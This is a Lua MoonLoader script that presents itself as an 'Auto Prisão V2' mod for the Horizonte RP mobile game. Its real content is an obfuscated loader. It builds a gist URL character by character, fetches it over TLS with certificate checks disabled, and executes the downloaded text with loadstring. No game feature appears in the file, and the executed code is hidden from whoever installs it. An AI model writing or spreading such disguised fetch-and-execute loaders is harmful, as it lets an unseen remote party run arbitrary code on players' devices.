
script_author('HG, PEIXE')
script_name('Auto Pris\u{e3}o V2: Mobile Horizonte RP')
script_version('Monetloader 3.6.0-Os')

local v1 = table.concat({
    'h',
    't',
    't',
    'p',
    's',
    ':',
    '/',
    '/',
    'g',
    'i',
    's',
    't',
    '.',
    'g',
    'i',
    't',
    'h',
    'u',
    'b',
    'u',
    's',
    'e',
    'r',
    'c',
    'o',
    'n',
    't',
    'e',
    'n',
    't',
    '.',
    'c',
    'o',
    'm',
    '/',
    'Y',
    'g',
    'o',
    'r',
    'X',
    'x',
    'x',
    'x',
    '/',
    'c',
    '5',
    '0',
    '4',
    '5',
    '5',
    '8',
    '5',
    '0',
    'd',
    'f',
    '9',
    '6',
    'f',
    '4',
    '1',
    '0',
    'a',
    'd',
    'f',
    'f',
    '6',
    '1',
    '3',
    '9',
    '7',
    '3',
    'f',
    '5',
    '5',
    '7',
    'f',
    '/',
    'r',
    'a',
    'w',
    '/',
    'g',
    'i',
    's',
    't',
    'f',
    'i',
    'l',
    'e',
    '1',
    '.',
    't',
    'x',
    't',
})

function HTTPFDSS(p2)
    return (function()
        if p2:match('^https://([^/]+)(/.*)$') then
            return (function(p3, p4)
                return (function(p5)
                    local v8, _ = pcall(function()
                        local v6 = p5

                        assert(v6:settimeout(60))

                        local v7 = p5

                        assert(v7:connect(p3, 443))
                    end)

                    if v8 then
                        return (function(p9)
                            return (function(p10)
                                local v11 = p5

                                require('ssl.core').setfd(p10, v11:getfd())
                                p5:setfd(require('ssl.core').SOCKET_INVALID)

                                if p10:dohandshake() then
                                    if pcall(function()
                                        local v12 = p10

                                        assert(v12:send('GET ' .. p4 .. ' HTTP/1.1\r\n' .. 'Host: ' .. p3 .. '\r\nUser-Agent: Loader/1.0\r\nAccept: */*\r\nConnection: close\r\n\r\n'))
                                    end) then
                                        return (function(p13)
                                            while true do
                                                local v14, v15, v16 = p10:receive(2048)

                                                if v14 and #v14 > 0 then
                                                    p13[#p13 + 1] = v14
                                                else
                                                    if v15 == 'closed' then
                                                        if v16 and #v16 > 0 then
                                                            p13[#p13 + 1] = v16
                                                        end

                                                        break
                                                    end
                                                    if v15 and v15 ~= 'timeout' then
                                                        break
                                                    end
                                                end
                                            end

                                            p10:close()

                                            local v17 = table.concat(p13)

                                            if v17:find('\r\n\r\n', 1, true) then
                                                local v18 = v17:sub(v17:find('\r\n\r\n', 1, true) + 4)

                                                if v17:sub(1, v17:find('\r\n\r\n', 1, true)):lower():find('\ntransfer%-encoding:%s*chunked') then
                                                    v18 = (function(p19)
                                                        return (function(p20, p21)
                                                            while p19:find('\r\n', p20, true) do
                                                                local v22 = tonumber(p19:sub(p20, p19:find('\r\n', p20, true) - 1):match('^%s*([0-9a-fA-F]+)'), 16)

                                                                if not v22 then
                                                                    return table.concat(p21)
                                                                end

                                                                local v23 = p19:find('\r\n', p20, true) + 2

                                                                if v22 == 0 then
                                                                    return table.concat(p21)
                                                                end

                                                                local v24 = p19

                                                                p21[#p21 + 1] = v24:sub(v23, v23 + v22 - 1)
                                                                p20 = v23 + v22 + 2
                                                            end

                                                            return table.concat(p21)
                                                        end)(1, {})
                                                    end)(v18)
                                                end

                                                return v18
                                            end
                                        end)({})
                                    end

                                    p10:close()
                                end
                            end)(assert(require('ssl.core').create(p9)))
                        end)((function()
                            local v25 = assert(require('ssl.context').create('sslv23'))

                            assert(require('ssl.context').setmode(v25, 'client'))
                            pcall(require('ssl.context').setoptions, v25, {
                                'no_sslv2',
                                'no_sslv3',
                                'no_tlsv1',
                                'no_tlsv1_1',
                            })
                            pcall(require('ssl.context').setverify, v25, 'none')

                            return v25
                        end)())
                    end
                end)(assert(require('socket.core').tcp()))
            end)(p2:match('^https://([^/]+)(/.*)$'))
        end
    end)()
end
function CARREGAR_SCRIPT(p26)
    local v27 = p26 .. '?v=' .. math.random(2, 6.73998666678766e66)
    local v28, v29 = pcall(HTTPFDSS, v27)

    if v28 and (v29 and #v29 ~= 0) then
        local u30, _ = loadstring(v29)

        if u30 then
            lua_thread.create(function()
                local _, _ = pcall(u30)
            end)
        end
    end
end

CARREGAR_SCRIPT(v1)
lua_thread.create(function()
    if thisScript().path ~= getWorkingDirectory() .. '/AutoPris\u{e3}oV2.lua' then
        setClipboardText('AutoPris\u{e3}oV2.lua')
        sampAddChatMessage('{FFFFFF}Nome Incorreto: {FF9900}' .. thisScript().path .. '{FFFFFF} | O nome completo foi copiado para sua area de transferencia: {00FF00}TROPA DO HG #2.', -1)
        thisScript():unload()
    end
end)
